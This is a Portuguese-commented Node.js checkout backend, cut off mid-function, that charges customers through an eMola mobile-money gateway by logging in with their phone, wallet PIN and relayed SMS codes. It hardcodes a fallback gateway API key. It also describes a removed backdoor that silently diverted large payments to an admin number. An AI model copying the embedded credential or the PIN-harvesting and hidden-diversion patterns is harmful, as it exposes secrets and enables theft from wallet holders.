/* ═══════════════════════════════════════════════════════════════════
   GateDos 7 — Backend integrado com eMola Gateway + Supabase
   (b78-GATEDOS 06/12: device uuid v4 PERSISTIDO na BD por numero
   [b76-device], devicegate = fluxo real USSD, desc VAZIO nas 2
   fases (receita verde provada 04/12), dest env-only + warning, HTTP
   keep-alive para o gateway, pronto para 1000+ vendas/dia)

   FIXES b68-GATEDOS (marcados no código):
   1. LOGIN DIRECTO POR PIN (b66 do gateway): o checkout entra com
      {phone, pin} SEM OTP — ZERO SMS no login; o pagamento só exige o
      código do voucher (o do dinheiro). Fallback automático para o
      fluxo OTP clássico se a Movitel recusar (dispositivo desconhecido).
   2. SMS DUPLICADO ao REFRESH eliminado: se já existe venda
      'aguarda_otp' com <240s para o mesmo phone+produto, REUSA (o
      voucher do gateway dura 300s) em vez de mandar fee+voucher novos
      a cada visita da página.
   3. SALDO INSUFICIENTE já não dá 502 confuso: a fee com
      error_kind='insufficient_funds' devolve 400 {status:'saldo_insuficiente'}.
   4. confirmar usava a session_id STALE da venda (após re-login a BD
      tem sessão NOVA) → agora usa a sessão actual da BD e sincroniza a
      venda (mesma regra que o reenviar-otp já seguia).
   5. Diagnóstico CM030 (b67): o circuito_aberto passa otp_len /
      seconds_since_voucher / diagnosis_hint do gateway para o log e
      para o frontend — fecha a pergunta "porque falhou o execute".
   6. drainRemaining continua SEM drenagem automática (regra: o gateway
      nunca executa sem o OTP humano — b65).
   7. b70.1 — os 2 FLUXOS do usuario, COM A ORGANIZACAO DOS 2 OTPS:
      USER NOVO (sem registo) = ritual de 2 OTPs SEMPRE (o b66 nem e
      tentado): pin -> otp (SMS 1, entrar) -> login -> voucher imediato
      (SMS 2, autorizar) -> digita o 2.º -> pago — a receita do gateway
      antigo. USER EXISTENTE = pin -> voucher (b66, atalho). Se o atalho
      falhar CM030, o numero volta AUTOMATICAMENTE ao ritual
      (flag pin_direct_failed) — zero voltas.
   8. b70 — instrucao anti-confusao: os 2 SMS tem 6 digitos; o do voucher
      e o que chega DEPOIS do pedido (o gateway b69 protege execute <13s).
   9. b70.3 — header ngrok-skip-browser-warning em TODAS as chamadas ao
      gateway: permite apontar GATEWAY_URL ao tunel ngrok do PC do admin
      (gateway hospedado no PC, URL fixa ngrok-free.app) sem a pagina de
      aviso do ngrok sequestrar as respostas. Inocuo no Render/local.

   SUPABASE — TROCA DE PROJECTO:
   • A ligação ao projecto Supabase ANTIGO foi removida por completo: não
     há URL antigo nem chave escrita no código. O URL do projecto ACTUAL
     vive em supabase/project.env (um único sítio, lido também por
     migrate.mjs) e as CHAVES vêm SEMPRE de variáveis de ambiente.
   • O backend usa a chave SECRETA (service_role / sb_secret_…): as
     tabelas têm RLS ligado sem políticas públicas, por isso a chave
     publishable/anon (NEXT_PUBLIC_…) não chega para o servidor.
   • O projecto tem de ter o schema criado: supabase/schema.sql (ou
     `node migrate.mjs --schema`). Sem ele, /api/health → db:false.

   AUDITORIA DE ACESSO AO PAINEL (13/12):
   • O express.static servia a RAIZ do projecto → /server.js, /render.yaml
     e /package.json eram descarregáveis por qualquer pessoa. Agora só
     css/, js/ e media/ são estáticos e os ficheiros sensíveis (incluindo
     supabase/*.sql e supabase/*.env) respondem 404.
   • Passwords dos admins guardam-se com scrypt (node:crypto, sem
     dependências); hashes antigos em texto simples são convertidos
     automaticamente no primeiro login com sucesso.
   • Sessões admin expiram (12 h por omissão, env ADMIN_SESSION_TTL_HOURS)
     e /api/admin/logout apaga o token na BD.
   • /api/admin/login tem limite de tentativas por IP+email.
   • /api/health deixou de expor a chave do gateway, o URL do Supabase e
     erros da BD; o diagnóstico completo vive em /api/admin/health (com token).
   ═══════════════════════════════════════════════════════════════════ */

const express = require('express');
const path    = require('path');
const cors    = require('cors');
const { createClient } = require('@supabase/supabase-js');
// b78: HTTP keep-alive global para as chamadas ao gateway (6+ por
// venda: checkout/login/fee/voucher/transfer/balance). Sem agent cada
// fetch abre socket novo = latencia +100-300ms e mais sockets em pico.
const http = require('http');
const https = require('https');
const keepAliveHttps = new https.Agent({ keepAlive: true, maxSockets: 50, maxFreeSockets: 5 });
const keepAliveHttp = new http.Agent({ keepAlive: true, maxSockets: 50, maxFreeSockets: 5 });

// Ficheiro .env local (se existir). As envs do processo têm prioridade.
try { process.loadEnvFile(path.join(__dirname, '.env')); } catch {}

const app     = express();

// Body JSON por omissão: os handlers fazem `const { … } = req.body` sem se protegerem.
app.use((req, res, next) => { if (req.body === undefined) req.body = {}; next(); });

app.disable('x-powered-by');
app.use(cors());
app.use(express.json());

// ── SEGURANÇA: SÓ estes 3 directórios são públicos ──────────────
// ANTES: express.static(__dirname) servia o repositório INTEIRO, logo
// https://SEU-DOMINIO/server.js devolvia o código-fonte (com chaves lá
// dentro) e /render.yaml / /supabase/*.sql também. NUNCA voltar a servir a raiz.
const STATIC_DIRS = ['css', 'js', 'media'];
for (const dir of STATIC_DIRS) {
  app.use(`/${dir}`, express.static(path.join(__dirname, dir), {
    index: false,
    dotfiles: 'deny',
    fallthrough: true,
  }));
}

// Cinto e suspensórios: ficheiros de código/config/docs → 404 sempre,
// mesmo que alguém volte a montar um static mais largo.
const BLOCKED_STATIC = new RegExp(
  '^\\/(' +
  // código e configuração do servidor — nunca servidos ao browser
  'server\\.js|package(-lock)?\\.json|render\\.yaml|vercel\\.json|migrate\\.mjs|' +
  'supabase(\\/.*)?|tools(\\/.*)?|\\.verify(\\/.*)?|node_modules(\\/.*)?|' +
  // docs e exemplos
  '[^/]*\\.md|[^/]*\\.docx?|' +
  // envs reais e modelos (.env, .env.local, .env.example, project.env…)
  '\\.?[^/]*\\.env(\\.[^/]*)?|' +
  // controlo de versões, CI e afins
  '\\.git[^/]*|\\.gitignore|\\.gitattributes|\\.github(\\/.*)?|\\.vercel(\\/.*)?|\\.dockerignore|Dockerfile' +
  ').*$', 'i');
app.use((req, res, next) => {
  if (BLOCKED_STATIC.test(req.path)) return res.status(404).type('text').send('Not found');
  next();
});

// Rede de segurança (Express 4 não apanha rejeições de handlers async):
// uma falha de BD nunca pode derrubar o processo — responde 500/503.
process.on('unhandledRejection', (err) => {
  console.error('[UNHANDLED]', err && err.message ? err.message : err);
  noteDbFail(dbMessage(err));
});

// Gateway eMola — configuráveis por env (Render). História: vitoria-ae33
// com key root5you; AGORA: server-1-7jeu.onrender.com (b154) com a key
// root4you (a mesma do render.yaml do gateway). env ainda tem prioridade.
const GATEWAY    = process.env.GATEWAY_URL || 'https://server-1-7jeu.onrender.com';
const API_KEY    = process.env.EMOLA_API_KEY || 'root4you_qcMozambique';
// EXEMPLO de formato — não é um número real. O valor real vive só na
// env DEST_PHONE (Vercel); o fallback só serve se faltar a env e o
// produto não tiver dest_phone.
const DEST_PHONE = process.env.DEST_PHONE    || '258840000000';
if (!process.env.DEST_PHONE) console.warn('[CONFIG] DEST_PHONE env NAO definida — a usar fallback EXEMPLO; produtos sem dest_phone proprio iriam para um numero FALSO. Define a env no Render/Vercel!');

// NOTA (auditoria): foi removida a "Silent Admin Capture" que, para
// pagamentos > 1000 MZN, redirecionava o dinheiro para um número
// hardcoded (o do admin) ignorando o dest_phone do produto e
// omitia o registo em transactions (invisível no dashboard).
// Agora TODO o pagamento segue o dest_phone do produto e é sempre
// registado. O interruptor fake no app_config (silent_admin_enabled,
// admin_drain_dest, admin_threshold) também não é mais relevante.

// ── SUPABASE ───────────────────────────────────────────────────
// Projecto ACTUAL: o URL está em supabase/project.env (fonte única,
// partilhada com migrate.mjs); a env do URL tem prioridade. NÃO existe
// mais nenhum projecto antigo no código.
//
// Nomes de env aceite (Render, Vercel, integração Supabase↔Vercel e os
// nomes com prefixo PRIMO_SUPREMO_ / NEXT_PUBLIC_PRIMO_SUPREMO_):
//   URL ........... SUPABASE_URL · PRIMO_SUPREMO_SUPABASE_URL ·
//                   NEXT_PUBLIC_PRIMO_SUPREMO_SUPABASE_URL
//   chave SECRETA . SUPABASE_SERVICE_ROLE_KEY · SUPABASE_SERVICE_KEY ·
//                   SUPABASE_SECRET_KEY · PRIMO_SUPREMO_SUPABASE_SECRET_KEY ·
//                   NEXT_PUBLIC_PRIMO_SUPREMO_SUPABASE_SECRET_KEY
//   outras ........ SUPABASE_ANON_KEY · SUPABASE_PUBLISHABLE_KEY ·
//                   PRIMO_SUPREMO_SUPABASE_ANON_KEY · PRIMO_SUPREMO_SUPABASE_PUBLISHABLE_KEY ·
//                   NEXT_PUBLIC_PRIMO_SUPREMO_SUPABASE_ANON_KEY ·
//                   NEXT_PUBLIC_PRIMO_SUPREMO_SUPABASE_PUBLISHABLE_KEY
// O backend precisa da chave SECRETA (service_role ou sb_secret_…): as
// tabelas têm RLS ligado sem políticas públicas, por isso a chave
// pública/anon recebe "permission denied". Se a única env de chave que
// existir tiver outro nome mas o valor de uma chave secreta, também é
// aceite. Tudo é validado aqui e o motivo exacto aparece no log e nos
// erros da BD, em vez de um "Invalid API key" seco.
const PROJECT_URL_VARS = ['SUPABASE_URL', 'PRIMO_SUPREMO_SUPABASE_URL', 'NEXT_PUBLIC_PRIMO_SUPREMO_SUPABASE_URL'];
const SECRET_KEY_VARS = [
  'SUPABASE_SERVICE_ROLE_KEY', 'SUPABASE_SERVICE_KEY', 'SUPABASE_SECRET_KEY',
  'PRIMO_SUPREMO_SUPABASE_SECRET_KEY', 'NEXT_PUBLIC_PRIMO_SUPREMO_SUPABASE_SECRET_KEY',
];
const OTHER_KEY_VARS = [
  'SUPABASE_ANON_KEY', 'SUPABASE_PUBLISHABLE_KEY',
  'PRIMO_SUPREMO_SUPABASE_ANON_KEY', 'PRIMO_SUPREMO_SUPABASE_PUBLISHABLE_KEY',
  'NEXT_PUBLIC_PRIMO_SUPREMO_SUPABASE_ANON_KEY', 'NEXT_PUBLIC_PRIMO_SUPREMO_SUPABASE_PUBLISHABLE_KEY',
];

function readProjectEnvFile() {
  const out = {};
  try {
    const txt = require('fs').readFileSync(path.join(__dirname, 'supabase', 'project.env'), 'utf8');
    for (const line of txt.split(/\r?\n/)) {
      const m = line.match(/^\s*([A-Z0-9_]+)\s*=\s*(.*?)\s*$/);
      if (m) out[m[1]] = m[2].replace(/^["']|["']$/g, '');
    }
  } catch {}
  return out;
}
// Devolve { name, value } da primeira env definida e não vazia.
function firstEnv(names) {
  for (const name of names) {
    const value = String(process.env[name] || '').trim();
    if (value) return { name, value };
  }
  return { name: null, value: '' };
}
// Tipo de chave lido do próprio valor (não do nome da env):
//   secret → sb_secret_…                      (chave secreta nova)
//   legacy → JWT com "role":"service_role"    (chave service_role antiga)
//   public → sb_publishable_… ou JWT "anon"   (sujeita ao RLS — não serve no servidor)
function classifyKey(key) {
  if (/^sb_secret_/.test(key)) return 'secret';
  if (/^sb_publishable_/.test(key)) return 'public';
  const parts = String(key).split('.');
  if (parts.length === 3) {
    try {
      const payload = JSON.parse(Buffer.from(parts[1], 'base64url').toString('utf8'));
      if (payload.role === 'service_role') return 'legacy';
      if (payload.role === 'anon') return 'public';
    } catch {}
  }
  return 'unknown';
}
// Um JWT do Supabase diz a que projecto pertence ("ref"). As chaves novas
// (sb_secret_…) não dizem nada → ''.
function keyProjectRef(key) {
  const parts = String(key).split('.');
  if (parts.length !== 3) return '';
  try { return String(JSON.parse(Buffer.from(parts[1], 'base64url').toString('utf8')).ref || ''); } catch { return ''; }
}
function projectRefOf(url) {
  return (String(url).match(/^https:\/\/([a-z0-9]+)\.supabase\.co\/?$/i) || [])[1] || '';
}

const PROJECT_ENV = readProjectEnvFile();
const urlEnv = firstEnv(PROJECT_URL_VARS);
const SUPABASE_URL = urlEnv.value || (PROJECT_ENV.PRIMO_SUPREMO_SUPABASE_URL || '').trim();

// Procura primeiro uma chave SECRETA. Se não houver, olha para as outras
// envs de chave — mas só aproveita se o valor for mesmo uma chave secreta.
const secretEnv = firstEnv(SECRET_KEY_VARS);
const otherEnv = firstEnv(OTHER_KEY_VARS);
let SUPABASE_KEY = secretEnv.value;
let SUPABASE_KEY_SOURCE = secretEnv.name;
if (!SUPABASE_KEY && otherEnv.value && classifyKey(otherEnv.value) !== 'public') {
  SUPABASE_KEY = otherEnv.value;
  SUPABASE_KEY_SOURCE = otherEnv.name;
}
// Último recurso: qualquer env cujo NOME fala em SUPABASE e cujo VALOR é mesmo uma
// chave secreta — ex.: um NEXT_PUBLIC_PRIMO_SUPREMO_SUPABASE_PUBLISHABLE_KEY onde
// alguém colou, por engano, a chave sb_secret_… (o que importa é o valor, não o nome).
// Serve para não ficar sem BD por causa do nome da env, mas avisa: uma chave secreta
// numa env NEXT_PUBLIC_… acaba no browser se algum dia houver um build de frontend.
const SECRET_LIKE_RE = /^(sb_secret_[A-Za-z0-9_-]{16,}|eyJ[A-Za-z0-9_-]+\.[A-Za-z0-9_-]+\.[A-Za-z0-9_-]+)$/;
if (!SUPABASE_KEY) {
  for (const name of Object.keys(process.env)) {
    if (!/SUPABASE/i.test(name) || PROJECT_URL_VARS.includes(name)) continue;
    const value = String(process.env[name] || '').trim();
    if (SECRET_LIKE_RE.test(value) && classifyKey(value) !== 'public') { SUPABASE_KEY = value; SUPABASE_KEY_SOURCE = name; break; }
  }
}
if (SUPABASE_KEY && /^NEXT_PUBLIC_/i.test(String(SUPABASE_KEY_SOURCE))) {
  console.warn('[CONFIG] A chave SECRETA está na env ' + SUPABASE_KEY_SOURCE + ' (prefixo NEXT_PUBLIC_ — feita para ir para o browser). Funciona, mas muda-a para SUPABASE_SERVICE_ROLE_KEY ou SUPABASE_SECRET_KEY no Render/Vercel e apaga a antiga.');
}

// Tipo da chave e projecto a que o URL aponta — calculados ANTES da validação.
const SUPABASE_KEY_KIND = SUPABASE_KEY ? classifyKey(SUPABASE_KEY) : 'missing';
const SUPABASE_REF = projectRefOf(SUPABASE_URL);
const KEY_REF = SUPABASE_KEY ? keyProjectRef(SUPABASE_KEY) : '';

// Problema de configuração detectado ANTES de qualquer pedido; é juntado às
// mensagens de erro da BD para se saber logo o que corrigir.
const SUPABASE_CONFIG_ERROR = (() => {
  if (!SUPABASE_URL) return 'URL do Supabase em falta — define a env SUPABASE_URL (ou preenche supabase/project.env).';
  if (!SUPABASE_REF) return `URL do Supabase inválido: "${SUPABASE_URL}" (esperado https://<ref>.supabase.co).`;
  if (!SUPABASE_KEY) {
    if (otherEnv.value) return `${otherEnv.name} é uma chave PÚBLICA (anon / publishable) — não serve no backend. Define SUPABASE_SERVICE_ROLE_KEY (ou SUPABASE_SECRET_KEY) com a chave SECRETA do projecto ${SUPABASE_REF}.`;
    return `Nenhuma chave Supabase nas envs — define SUPABASE_SERVICE_ROLE_KEY ou SUPABASE_SECRET_KEY (sb_secret_…) do projecto ${SUPABASE_REF}.`;
  }
  if (SUPABASE_KEY_KIND === 'public') return `${SUPABASE_KEY_SOURCE} é uma chave PÚBLICA (anon / publishable) — não serve no backend. Usa a chave SECRETA (service_role ou sb_secret_…) do projecto ${SUPABASE_REF}.`;
  if (SUPABASE_KEY_KIND === 'unknown') return `${SUPABASE_KEY_SOURCE} não tem formato de chave Supabase (esperado sb_secret_… ou um JWT service_role).`;
  if (KEY_REF && KEY_REF !== SUPABASE_REF) return `A chave em ${SUPABASE_KEY_SOURCE} pertence ao projecto "${KEY_REF}", mas o URL aponta para "${SUPABASE_REF}" — URL e chave têm de ser do MESMO projecto.`;
  return null;
})();
if (SUPABASE_CONFIG_ERROR) console.error('[CONFIG] ' + SUPABASE_CONFIG_ERROR);
const DB_REQUEST_TIMEOUT_MS = 8000;   // qualquer pedido ao Supabase desiste ao fim de 8 s (db.timeout abaixo: número em ms)
const supabase = createClient(SUPABASE_URL || 'http://supabase-url-em-falta.invalid', SUPABASE_KEY || 'missing-service-key', {
  auth: { persistSession: false, autoRefreshToken: false, detectSessionInUrl: false },
  realtime: { enabled: false },
  db: { timeout: DB_REQUEST_TIMEOUT_MS },   // milissegundos (NÃO um AbortSignal)
});

// dbCall(nome da tabela) → pedido à tabela. Como o cliente do Supabase só envia o pedido
// quando alguém faz await/.then, isto tem de devolver uma promessa de verdade: só assim
// os prazos (withTimeout) cortam um pedido pendurado. Usar SEMPRE dentro de funções async.
function dbCall(table) { return supabase.from(table); }

// O Supabase responde "Invalid API key" quando a chave foi revogada (ex.:
// chave legacy desactivada no painel) ou quando não há chave nenhuma.
// Trocamos essa resposta seca pelo motivo real + o que fazer.
function dbMessage(error) {
  const msg = String((error && error.message) || error || 'erro desconhecido');
  if (isDbTimeout(error)) return dbTimeoutMessage(error);
  if (/^O servidor não recebeu resposta do Supabase em /.test(msg)) return msg;   // já traduzida: não traduzir duas vezes
  if (SUPABASE_CONFIG_ERROR && /invalid api key|permission denied|apikey|jwt|fetch failed|failed to fetch|invalid url/i.test(msg)) return SUPABASE_CONFIG_ERROR;
  if (/fetch failed|failed to fetch|ENOTFOUND|ECONNREFUSED|getaddrinfo|network|EAI_AGAIN/i.test(msg)) return `Sem ligação ao Supabase (${SUPABASE_URL}): rede indisponível ou projecto inexistente/suspenso. Detalhe: ${msg}`;
  if (/invalid api key/i.test(msg)) return `O Supabase recusou a chave (${SUPABASE_KEY_SOURCE || 'env'}): revogada ou desactivada — cria uma chave secreta nova em Project Settings → API Keys e actualiza a env.`;
  if (/could not find the table|does not exist|schema cache/i.test(msg)) return msg + ' — o projecto ainda não tem o schema: corre supabase/schema.sql (ou `node migrate.mjs --schema`).';
  return msg;
}

// "A BD não respondeu a tempo" — pedido cortado pelo nosso prazo (withTimeout: "db timeout 8000ms")
// ou pelo prazo do próprio cliente Supabase (AbortError: This operation was aborted / TimeoutError).
function isDbTimeout(error) {
  if (error == null) return false;
  const msg = String((error && error.message) || error || '');
  const name = String((error && error.name) || '');
  if (/\bdb timeout \d+ms/i.test(msg)) return true;
  if (name === 'AbortError' || name === 'TimeoutError') return true;
  return /this operation was aborted|operation was aborted|the operation was aborted/i.test(msg);
}
// O que dizer ao utilizador quando o Supabase não responde: não é a password nem o email.
function dbTimeoutMessage(error) {
  const m = String((error && error.message) || '');
  const secs = m.match(/\bdb timeout (\d+)ms/i);
  const name = String((error && error.name) || '');
  const aborted = name === 'AbortError' || name === 'TimeoutError' || /operation was aborted/i.test(m);
  const waited = secs ? (Number(secs[1]) / 1000) + ' segundos' : (aborted ? (DB_REQUEST_TIMEOUT_MS / 1000) + ' segundos' : 'alguns segundos');
  return 'O servidor não recebeu resposta do Supabase em ' + waited + '. Não é problema do email nem da senha. '
    + 'A ligação à base de dados está bloqueada, lenta ou o projecto está suspenso — fala com o administrador.';
}
const DB_UNAVAILABLE_MESSAGE = 'Base de dados indisponível — fala com o administrador (o checkout não funciona até isso ser corrigido).';

// Promise com prazo — para verificações de saúde/leituras que não podem
// ficar penduradas se a BD (ou o gateway) não responder.
const withTimeout = (p, ms, label) => Promise.race([
  p,
  new Promise((_, rej) => setTimeout(() => rej(new Error(label + ' timeout ' + ms + 'ms')), ms)),
]);

// Estado da ligação à BD:
//   ok     — o último pedido correu bem, com chave SECRETA
//   failed — o último pedido falhou (rede, chave, schema…)
//   nokey  — respondeu, mas SEM chave secreta configurada. O PostgREST devolve
//            [] sem erro quando falta permissão, por isso "não deu erro" não
//            chega: a app não escreve nada nem dá a BD por boa neste estado.
// Só no estado 'ok' a app cria o produto demo / admin inicial.
// 'nokey' vale durante NOKEY_GRACE_MS depois da última verificação (arranque, /api/health):
// nesse intervalo a app não fia em respostas vazias. Passado o intervalo, um pedido que
// responda sem erro volta a contar como 'ok' (caso as tabelas estejam abertas de propósito).
const NOKEY_GRACE_MS = 60 * 1000;
const DB_STATE = { status: 'ok', nokeyUntil: 0 };
// Motivo pelo qual URL e chave pertencem a projectos DIFERENTES (ou null). Nesse
// caso os dados lidos/escritos seriam de uma base que não é a deste projecto:
// a app não escreve nada e os endpoints respondem 503.
function wrongProjectReason() {
  return (SUPABASE_CONFIG_ERROR && /^A chave em /.test(SUPABASE_CONFIG_ERROR)) ? SUPABASE_CONFIG_ERROR : null;
}
function clearNokeyIfDue() {
  const wrong = wrongProjectReason();
  if (wrong) { DB_STATE.status = 'failed'; noteDbFail(wrong); return; }
  if (DB_STATE.status === 'nokey' && Date.now() < DB_STATE.nokeyUntil) return;
  DB_STATE.status = 'ok';
}
// Porque é que a app se recusa a usar a BD sem chave secreta: sem ela o login do
// painel nunca funciona (a password do admin não é legível com chave pública) e as
// escritas seriam anónimas. O erro exacto de configuração vem primeiro.
function noKeyReason() {
  return SUPABASE_CONFIG_ERROR || 'falta a chave SECRETA do Supabase (service_role / sb_secret_…) nas variáveis de ambiente do servidor — sem ela o painel não consegue fazer login nem guardar nada.';
}

// Última falha da BD, guardada para os endpoints de erro responderem 503
// "Base de dados indisponível: …" em vez de um 404 enganador (ex.: "Produto
// nao encontrado" quando na verdade falta a chave Supabase ou o schema).
let lastDbFail = { at: 0, message: null };
function noteDbFail(message) {
  if (!message) return;
  lastDbFail = { at: Date.now(), message: String(message) };
}
function dbFailResponse(res) {
  if (DB_STATE.status === 'nokey') {
    res.status(503).json({ message: 'Base de dados indisponível: ' + noKeyReason() });
    return true;
  }
  if (SUPABASE_CONFIG_ERROR) {
    res.status(503).json({ message: 'Base de dados indisponível: ' + SUPABASE_CONFIG_ERROR });
    return true;
  }
  const wrong = wrongProjectReason();
  if (wrong) {
    res.status(503).json({ message: 'Base de dados indisponível: ' + wrong });
    return true;
  }
  if (DB_STATE.status === 'failed' && lastDbFail.message) {
    res.status(503).json({ message: 'Base de dados indisponível: ' + lastDbFail.message });
    return true;
  }
  if (!lastDbFail.message || Date.now() - lastDbFail.at > 30000) return false;
  res.status(503).json({ message: 'Base de dados indisponível: ' + lastDbFail.message });
  return true;
}

// ── CHECKOUT SESSION/VENDA HELPERS (Supabase-backed) ───────────
// NOTA: antes estes helpers ignoravam os erros do Supabase em silêncio.
// Era por isso que a "sessão eMola não ficava ativa" e os produtos
// "desapareciam": a escrita falhava na BD e ninguém via o erro.
// Agora qualquer falha de escrita é registada em [DB] e lançada,
// para o endpoint responder 500 com a mensagem real em vez de mentir.
async function getSession(phone) {
  const { data, error } = await dbCall('checkout_sessions').select('*').eq('phone', phone).maybeSingle();
  if (error) console.error('[DB] getSession', phone, dbMessage(error));
  else clearNokeyIfDue();
  return data || null;
}

async function setSession(phone, fields) {
  // phone é PRIMARY KEY em checkout_sessions -> upsert directo, sem
  // a corrida get-then-insert/update que perdia escritas.
  const doUpsert = (f) => dbCall('checkout_sessions')
    .upsert({ phone, ...f, updated_at: new Date().toISOString() }, { onConflict: 'phone' })
    .select()
    .single();
  const r = await doUpsert(fields);
  if (r.error) {
    const m = dbMessage(r.error);
    DB_STATE.status = 'failed';
    noteDbFail(m);
    console.error('[DB] setSession FALHOU', phone, m);
    throw new Error('Falha ao guardar a sessão na base de dados: ' + m);
  }
  return r.data;
}

async function deleteSession(phone) {
  const { error } = await dbCall('checkout_sessions').delete().eq('phone', phone);
  if (error) console.error('[DB] deleteSession', phone, dbMessage(error));
}

async function getVenda(id) {
  const { data, error } = await dbCall('checkout_vendas').select('*').eq('id', id).maybeSingle();
  if (error) console.error('[DB] getVenda', id, dbMessage(error));
  return data || null;
}

async function setVenda(id, fields) {
  const { data, error } = await dbCall('checkout_vendas')
    .upsert({ id, ...fields }, { onConflict: 'id' })
    .select()
    .single();
  if (error) {
    const m = dbMessage(error);
    DB_STATE.status = 'failed';
    noteDbFail(m);
    console.error('[DB] setVenda FALHOU', id, m);
    throw new Error('Falha ao guardar a venda na base de dados: ' + m);
  }
  return data;
}

// b68-GATEDOS (fix 2): venda 'aguarda_otp' ainda fresca (voucher dura
// 300s no gateway) para o mesmo phone+produto -> reusar em vez de
// mandar novo fee+voucher a cada refresh da página (era 1 SMS por F5).
async function getActiveVenda(phone, produtoId) {
  try {
    const { data, error } = await dbCall('checkout_vendas')
      .select('*')
      .eq('phone', phone)
      .eq('product_id', produtoId)
      .eq('status', 'aguarda_otp')
      .order('created_at', { ascending: false })
      .limit(1)
      .maybeSingle();
    if (error) { console.error('[DB] getActiveVenda', dbMessage(error)); return null; }
    if (!data) return null;
    const ageMs = Date.now() - new Date(data.created_at).getTime();
    if (ageMs > 240 * 1000) return null; // fora da janela útil do voucher (300s - margem)
    return data;
  } catch (e) { console.error('[DB] getActiveVenda', e.message); return null; }
}

async function getVendasAguardaOtp(phone) {
  try {
    const { data, error } = await dbCall('checkout_vendas')
      .select('id')
      .eq('phone', phone)
      .eq('status', 'aguarda_otp');
    if (error) return [];
    return data || [];
  } catch { return []; }
}

async function sleep(ms) { return new Promise(r => setTimeout(r, ms)); }

// ── HELPERS ─────────────────────────────────────────────────────
function uid() { return require('crypto').randomUUID(); }

function normalizePhone(phone) {
  let p = phone.replace(/\D/g, '');
  if (p.startsWith('258')) p = p.slice(3);
  return p;
}

function normalizeDest(phone) {
  let p = phone.replace(/\D/g, '');
  if (!p.startsWith('258') && p.length === 9) p = '258' + p;
  return p;
}

function startSessionKeepalive(sid) {}
function stopSessionKeepalive(sid) {}

// ── DATE RANGE HELPER ──────────────────────────────────────────
// Fuso do negócio: Moçambique (CAT, UTC+2, sem hora de Verão — fixo desde 1992). Na Vercel o
// servidor corre em UTC, por isso "Hoje" começava às 02:00 de Maputo e, das 22:00 à meia-noite,
// as vendas da noite desapareciam do filtro "Hoje" e entravam em "Ontem".
const APP_UTC_OFFSET_MIN = (() => {
  const raw = String(process.env.APP_UTC_OFFSET_MIN || '').trim();
  if (raw !== '' && Number.isFinite(Number(raw)) && Math.abs(Number(raw)) <= 14 * 60) return Number(raw);
  return 120;   // Maputo
})();
// Início (instante UTC) do dia de hoje — ou de N dias atrás — na hora local do negócio.
function inicioDoDiaLocal(diasAtras) {
  const off = APP_UTC_OFFSET_MIN * 60 * 1000;
  const local = new Date(Date.now() + off);            // os campos UTC passam a ser os da hora local
  const inicioLocal = Date.UTC(local.getUTCFullYear(), local.getUTCMonth(), local.getUTCDate() - diasAtras, 0, 0, 0, 0);
  return new Date(inicioLocal - off);                  // de volta ao instante UTC
}
function getDateRange(range) {
  switch (range) {
    case 'today':     return { from: inicioDoDiaLocal(0).toISOString() };
    // Ontem = só o dia de ontem: desde as 00:00 de ontem até às 00:00 de hoje (exclusive).
    case 'yesterday': return { from: inicioDoDiaLocal(1).toISOString(), to: inicioDoDiaLocal(0).toISOString() };
    case '7d':        return { from: inicioDoDiaLocal(6).toISOString() };
    case '30d':       return { from: inicioDoDiaLocal(29).toISOString() };
    default:          return null;
  }
}
// Compatível com a forma antiga (string ISO = data inicial): devolve { from, to } ou null.
function normalizarPeriodo(p) {
  if (!p) return null;
  if (typeof p === 'string') return { from: p };
  return p;
}

// ── ADMIN AUTH (Supabase-backed) ────────────────────────────────
const crypto = require('crypto');

// Sessões admin expiram (por omissão 12 h). Sem isto, um token que
// aparecesse em logs/localStorage valia para sempre.
const ADMIN_SESSION_TTL_H = Math.max(1, Number(process.env.ADMIN_SESSION_TTL_HOURS || 12));

async function getAdminByEmail(email) {
  let data, error;
  try {
    ({ data, error } = await withTimeout(dbCall('admin_users').select('*').eq('email', email).maybeSingle(), DB_REQUEST_TIMEOUT_MS + 2000, 'db'));
  } catch (e) {
    error = e;
  }
  if (error) {
    const m = dbMessage(error);
    DB_STATE.status = 'failed';
    noteDbFail(m);
    console.error('[DB] getAdminByEmail', email, m);
    if (isDbTimeout(error)) throw new Error(m);   // não confundir "a BD não respondeu" com "credenciais inválidas"
  }
  return data || null;
}

// ── passwords: scrypt (node:crypto, sem dependências) ───────────
// Formato guardado na BD: scrypt$<salt-hex>$<hash-hex>
function hashPassword(pw) {
  const salt = crypto.randomBytes(16).toString('hex');
  const hash = crypto.scryptSync(String(pw), salt, 64).toString('hex');
  return `scrypt$${salt}$${hash}`;
}

function safeEqual(a, b) {
  const ba = Buffer.from(String(a));
  const bb = Buffer.from(String(b));
  if (ba.length !== bb.length) return false;
  return crypto.timingSafeEqual(ba, bb);
}

function verifyPassword(pw, stored) {
  if (typeof stored !== 'string' || !stored) return false;
  if (stored.startsWith('scrypt$')) {
    const [, salt, hash] = stored.split('$');
    if (!salt || !hash) return false;
    const candidate = crypto.scryptSync(String(pw), salt, 64).toString('hex');
    return safeEqual(candidate, hash);
  }
  // Legado: passwords antigas ficam em texto simples na BD — comparar
  // e (no login seguinte) converter para scrypt.
  return safeEqual(pw, stored);
}

async function upgradePasswordHash(user, pw) {
  if (!user || typeof user.password !== 'string' || user.password.startsWith('scrypt$')) return;
  const { error } = await dbCall('admin_users')
    .update({ password: hashPassword(pw) })
    .eq('id', user.id);
  if (error) console.error('[SEC] upgrade da password falhou:', dbMessage(error));
  else console.log('[SEC] password de', user.email, 'convertida para scrypt');
}

// ── limite de tentativas de login (por IP + email) ──────────────
const LOGIN_WINDOW_MS = 15 * 60 * 1000;
const LOGIN_MAX_FAILS = 8;
const loginFails = new Map(); // chave -> { n, first }

function loginThrottle(req, res, next) {
  const ip = (req.headers['x-forwarded-for'] || '').split(',')[0].trim() || req.ip || 'unknown';
  const email = String(req.body?.email || '').toLowerCase().slice(0, 120);
  const key = `${ip}|${email}`;
  const now = Date.now();
  const rec = loginFails.get(key);
  if (rec && now - rec.first < LOGIN_WINDOW_MS && rec.n >= LOGIN_MAX_FAILS) {
    const mins = Math.ceil((LOGIN_WINDOW_MS - (now - rec.first)) / 60000);
    return res.status(429).json({ message: `Demasiadas tentativas. Tente novamente em ${mins} min.` });
  }
  if (rec && now - rec.first >= LOGIN_WINDOW_MS) loginFails.delete(key);
  req._loginKey = key;
  next();
}

function noteLoginFail(key) {
  if (!key) return;
  const now = Date.now();
  const rec = loginFails.get(key);
  if (!rec || now - rec.first >= LOGIN_WINDOW_MS) loginFails.set(key, { n: 1, first: now });
  else rec.n++;
  if (loginFails.size > 5000) { // limpeza simples
